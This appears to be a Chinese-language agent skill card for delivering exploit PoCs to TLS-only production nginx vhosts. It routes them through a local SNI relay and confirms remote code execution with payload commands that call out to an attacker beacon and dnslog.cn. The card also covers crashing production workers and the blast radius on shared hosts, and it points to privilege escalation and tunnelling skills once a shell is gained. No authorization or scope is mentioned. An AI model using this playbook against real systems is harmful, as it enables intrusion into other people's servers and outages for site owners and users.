---
name: remote-poc-delivery-verification
aliases: ["裸socket打https打不通", "怎么确认对面收到包", "包发出去对面没反应", "只有443端口的站怎么打"]
description: Use when a raw-socket PoC must hit a TLS-only vhost.
---

# 远程 PoC 投递与执行确证

PoC 自报「已执行」不算证据；crash 不算 RCE。本卡管两件事：怎么把只讲裸 TCP/HTTP 的 PoC 送进 TLS-only 生产面，以及怎么用独立回调把「执行了」证成铁证。

## 何时用

- 手上 PoC 用 `socket.connect()` 直连（curl/raw HTTP），目标漏洞 vhost 只在 443 + SNI 上
- nginx/OpenResty 类 rewrite、header、upstream 漏洞，源站按 Host/SNI 分流
- 任何 PoC 打印 `executed` / `success` / `pwned`，需要第三方视角确认
- 打生产目标前要先划清 blast radius（共享 worker/master）

## 步骤

1. **定 vhost 与端口。** `dig +short A <host>` 确认 IP，`curl -sSk -H 'Host: <vhost>' https://<IP>/<已知接口>` 拿应用特征响应（错误码/JSON 字段/Server 头）。没有基线后面无法判断 relay 打到了谁。
2. **起本地 TLS relay。** 完整脚本见 `scripts/tls_relay.py`：`127.0.0.1:19321 → <IP>:443`，`server_hostname=<vhost>` 设 SNI，`check_hostname=False`、`verify_mode=CERT_NONE`，双向字节转发。
3. **验证 relay 落点。** `curl -sS http://127.0.0.1:19321/<已知接口>` 必须回第 1 步的特征响应；不对就是打到了 default vhost，改 SNI/端口重来。
4. **载荷带唯一 token。** 命令里嵌随机标记：`curl -s https://<beacon>/poc?t=<rand>`，同时备一条 `nslookup <rand>.dnslog.cn`。
5. **跑 PoC 指向 relay。** `python3 poc.py --host 127.0.0.1 --port 19321 --cmd '<payload>'`。
6. **双通道确证。** 等 15–30s 查信标 access log 与 dnslog 记录；**两条都空 = 没有执行**，无论 PoC 打印什么。
7. **按证据分级落 STATUS。** worker 崩溃/服务抖动 = L3(DoS)；带 token 的回调命中、可控回显、落盘可读 = L4(RCE)。

## 判决规则（硬）

- **PoC 的 `system(...) executed` 是它自己的乐观输出**，很多 PoC 在「溢出触发 + worker 崩溃」时就打印 executed。只认独立回调。
- **远程 L4 失败最常见的原因是缺堆地址泄露**：ASLR 下 lab 调好的堆布局不可移植，这不是配置不匹配。配置对的证据是 L3 能稳定打崩 worker。
- **共享 master 的 blast radius**：同一 443 上的所有 vhost 共用一个 nginx master，崩一个 worker 其余 vhost 瞬断 502 后自愈；打之前先确认目标 vhost 与主站是否同机，记 STATUS。
- **回调可能被目标出网策略拦**：HTTPS 信标和 DNS log 双通道，一空一响仍可判执行；两空才判未执行。只放行 DNS 的环境优先 DNS 通道。
- **信标证书要真**：目标侧 `curl` 默认校验证书，自签会让命令失败伪装成「没执行」。用 Let's Encrypt（如 `<ip>.sslip.io`）或命令加 `-k`。

## 不要做

- 拿 PoC 的 stdout 当 RCE 证据写报告/STATUS
- 在没验证 relay 落点的情况下开打（打到 default vhost 会得到「PoC 无效」的假结论）
- 远程崩 worker 后反复连打制造长时间不可用——崩一次拿到 L3 证据即可
- 把 vendor 的 PoC 直接塞进 `tools/`（放 `poc-db/`）

## 衔接

- nginx rewrite 类漏洞本体 → `nginx-rift-cve-2026-42945`
- 需要源站/真实 IP → `cdn-origin-tracing`
- 单主机全链路 → `single-host-external-pentest`
- 拿到 shell 后 → `linux-privilege-escalation` / `internal-tunnel`

---

## 脚本清单

本卡自带 1 个脚本（`scripts/` 目录），全部可 `-h` / `--help` 查看参数。

| 文件 | 用途 |
|---|---|
| `tls_relay.py` | Local TLS bridge for raw-socket PoCs aimed at a TLS-only / SNI-routed vhost. |

```bash
cd /root/.hermes/skills/security-ops/remote-poc-delivery-verification/scripts
for f in *.py *.sh; do [ -e "$f" ] || continue; echo "=== $f"; head -3 "$f" | sed -n "/^#/p" | head -2; done
```
